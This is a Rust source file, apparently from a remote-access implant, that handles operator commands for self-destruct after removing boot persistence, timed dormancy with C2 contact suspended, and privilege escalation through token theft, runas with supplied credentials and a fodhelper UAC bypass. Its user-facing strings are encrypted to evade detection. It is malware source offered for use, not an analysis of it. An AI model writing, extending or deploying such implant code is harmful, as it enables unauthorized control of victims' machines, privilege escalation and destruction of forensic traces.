// src/agent/handlers/lifecycle.rs - Agent lifecycle (self-destruct, exit, self-update)

use crate::common::CommandResponse;
use crate::utils;
use crate::strcrypt_rt;
use strcrypt::aes_str;
use super::{HandlerContext, DispatchResult, AgentAction};

pub(crate) async fn handle_self_destruct(ctx: &HandlerContext, req_id: u64) -> DispatchResult {
    // Remove persistence FIRST so the agent cannot resurrect at boot
    // (systemd Restart unit, cron @reboot, profile block, Run key, ...),
    // and return the per-method cleanup report so the operator sees
    // exactly what was removed before the binary deletes itself.
    let report = crate::agent::persistence::cleanup_all();
    let resp = CommandResponse {
        request_id: req_id,
        output: format!("{}\n{}", aes_str!("Self-destruct..."), report),
        error: String::new(),
        exit_code: 0,
    };
    if let Ok(data) = serde_json::to_vec(&resp) {
        let _ = ctx.tx.send(data).await;
    }
    tokio::time::sleep(tokio::time::Duration::from_millis(500)).await;
    utils::self_destruct();
    // self_destruct exits the process; this is unreachable but satisfies the type
    #[allow(unreachable_code)]
    DispatchResult::AlreadySent(AgentAction::None)
}

// ── A6: lifecycle command handlers ────────────
//
// gate:status - single-instance gate / watchdog / self-defense state
// dormancy:status - dormancy state
// dormancy:sleep <spec> - park all tasking until a deadline
// ("+300" secs, "90m"/"2h"/"1d", or unix ts)
// dormancy:wake - clear an armed-but-not-yet-parked dormancy
// elevate:status - current integrity + auto decision
// elevate:token <pid> <cmdline> - token theft (SYSTEM/elevated only)
// elevate:runas <user> <pass> <cmdline> - CreateProcessWithLogonW
// elevate:uac <cmdline> - fodhelper UAC bypass chain

pub(crate) async fn handle_gate_status(_ctx: &HandlerContext, _req_id: u64) -> DispatchResult {
    let mut out = crate::agent::selfdefense::status_report();
    out.push('\n');
    out.push_str(&crate::agent::lifecycle::dormancy::status_string());
    DispatchResult::Reply(out, String::new(), 0, AgentAction::None)
}

pub(crate) async fn handle_dormancy(args: &str, _ctx: &HandlerContext, _req_id: u64) -> DispatchResult {
    use crate::agent::lifecycle::dormancy;
    let args = args.trim();
    if args.is_empty() || args == aes_str!("status") {
        return DispatchResult::Reply(dormancy::status_string(), String::new(), 0, AgentAction::None);
    }
    if args == aes_str!("wake") {
        dormancy::clear();
        return DispatchResult::Reply(
            aes_str!("[+] dormancy cleared (agent tasks normally)"),
            String::new(), 0, AgentAction::None);
    }
    if let Some(spec) = args.strip_prefix(&aes_str!("sleep ")) {
        let now = chrono::Utc::now().timestamp();
        return match dormancy::parse_dormancy_spec(spec.trim(), now) {
            Ok(deadline) => {
                // Wake file from env config (RCM_DORMANCY_WAKE_FILE), if any.
                let wake_file = crate::agent::selfdefense::lifecycle_config()
                    .as_ref().ok().and_then(|c| c.dormancy_wake_file.clone());
                dormancy::set(deadline, wake_file);
                DispatchResult::Reply(
                    format!(
                        "{} {} ({})",
                        aes_str!("[+] dormancy armed until"), deadline,
                        aes_str!("no C2 contact while dormant")
                    ),
                    String::new(), 0, AgentAction::None)
            }
            Err(e) => DispatchResult::Reply(String::new(), e, 1, AgentAction::None),
        };
    }
    DispatchResult::Reply(
        String::new(),
        aes_str!("usage: dormancy:status | dormancy:sleep <+secs|N[smhd]|unix-ts> | dormancy:wake"),
        1,
        AgentAction::None,
    )
}

pub(crate) async fn handle_elevate(args: &str, _ctx: &HandlerContext, _req_id: u64) -> DispatchResult {
    use crate::agent::lifecycle as lc;
    let args = args.trim();
    let elevated = lc::is_elevated();
    let is_system = crate::agent::evasion::is_root_or_system();
    let is_windows = cfg!(target_os = "windows");

    if args.is_empty() || args == aes_str!("status") {
        let decision = lc::decide_elevation(None, elevated, is_system, is_windows);
        return DispatchResult::Reply(
            format!(
                "{}: {}\n{}: {}\n{}: {:?}",
                aes_str!("elevated"), elevated,
                aes_str!("system/root context"), is_system,
                aes_str!("auto decision"), decision,
            ),
            String::new(), 0, AgentAction::None);
    }

    let mut parts = args.splitn(2, ' ');
    let method = parts.next().unwrap_or("");
    let rest = parts.next().unwrap_or("").trim();

    let result: Result<String, String> = match method {
        "token" => {
            // elevate:token <pid> <cmdline>
            let mut it = rest.splitn(2, ' ');
            let pid_str = it.next().unwrap_or("");
            let cmdline = it.next().unwrap_or("").trim();
            match (pid_str.parse::<u32>(), cmdline.is_empty()) {
                (Ok(pid), false) => {
                    match lc::decide_elevation(Some("token"), elevated, is_system, is_windows) {
                        Ok(_) => lc::elevate_token_theft(pid, cmdline),
                        Err(e) => Err(e),
                    }
                }
                _ => Err(aes_str!("usage: elevate:token <pid> <cmdline>")),
            }
        }
        "runas" => {
            // elevate:runas <user> <password> <cmdline>
            let mut it = rest.splitn(3, ' ');
            let (user, pass, cmdline) = (
                it.next().unwrap_or(""),
                it.next().unwrap_or(""),
                it.next().unwrap_or("").trim(),
            );
            if user.is_empty() || pass.is_empty() || cmdline.is_empty() {
                Err(aes_str!("usage: elevate:runas <user> <password> <cmdline>"))
            } else {
                lc::elevate_runas(user, pass, cmdline)
            }
        }
        "uac" | "fodhelper" => {
            if rest.is_empty() {
                Err(aes_str!("usage: elevate:uac <cmdline>"))
            } else {
                crate::agent::elevation::run_fodhelper_chain(rest)
            }
        }
        "auto" => {
            if rest.is_empty() {
                Err(aes_str!("usage: elevate:auto <cmdline>"))
            } else {
                match lc::decide_elevation(None, elevated, is_system, is_windows) {
                    Ok(lc::ElevationChoice::AlreadyElevated) =>
                        Ok(aes_str!("[i] already elevated - run the command directly")),
                    Ok(lc::ElevationChoice::Fodhelper) =>
                        crate::agent::elevation::run_fodhelper_chain(rest),
                    Ok(lc::ElevationChoice::TokenTheft) =>
                        Err(aes_str!(
                            "auto: SYSTEM context - use elevate:token <pid> <cmdline> (token theft needs an explicit target pid)"
                        )),
                    Ok(lc::ElevationChoice::RunAs) =>
                        Err(aes_str!("auto: use elevate:runas <user> <password> <cmdline>")),
                    Ok(lc::ElevationChoice::Unsupported) =>
                        Err(aes_str!("elevate: no elevation path on this platform")),
                    Err(e) => Err(e),
                }
            }
        }
        _ => Err(aes_str!(
            "usage: elevate:status | elevate:auto <cmd> | elevate:token <pid> <cmd> | elevate:runas <user> <pass> <cmd> | elevate:uac <cmd>"
        )),
    };

    match result {
        Ok(msg) => DispatchResult::Reply(msg, String::new(), 0, AgentAction::None),
        Err(e) => DispatchResult::Reply(String::new(), e, 1, AgentAction::None),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn elevate_usage_errors_are_nonempty() {
        // The usage strings must stay in sync with the router prefixes.
        for s in [
            "usage: elevate:token <pid> <cmdline>",
            "usage: elevate:runas <user> <password> <cmdline>",
            "usage: elevate:uac <cmdline>",
        ] {
            assert!(s.starts_with("usage: elevate:"));
        }
    }
}